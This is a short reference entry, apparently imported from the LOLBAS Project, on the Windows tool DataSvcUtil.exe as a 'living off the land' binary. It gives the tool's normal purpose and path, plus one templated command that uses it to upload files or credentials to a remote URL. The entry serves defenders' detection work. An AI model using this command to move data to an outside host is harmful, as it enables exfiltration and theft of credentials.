---
title: "DataSvcUtil.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, upload]
---
# DataSvcUtil.exe

DataSvcUtil.exe is a command-line tool provided by WCF Data Services that consumes an Open Data Protocol (OData) feed and generates the client data service classes that are needed to access a data service from a .NET Framework client application.

## How attackers use it
- **Upload** (T1567): Upload file, credentials or data exfiltration in general
  `DataSvcUtil /out:{PATH_ABSOLUTE} /uri:{REMOTEURL}`

## Normal locations
- `C:\Windows\Microsoft.NET\Framework64\v3.5\DataSvcUtil.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
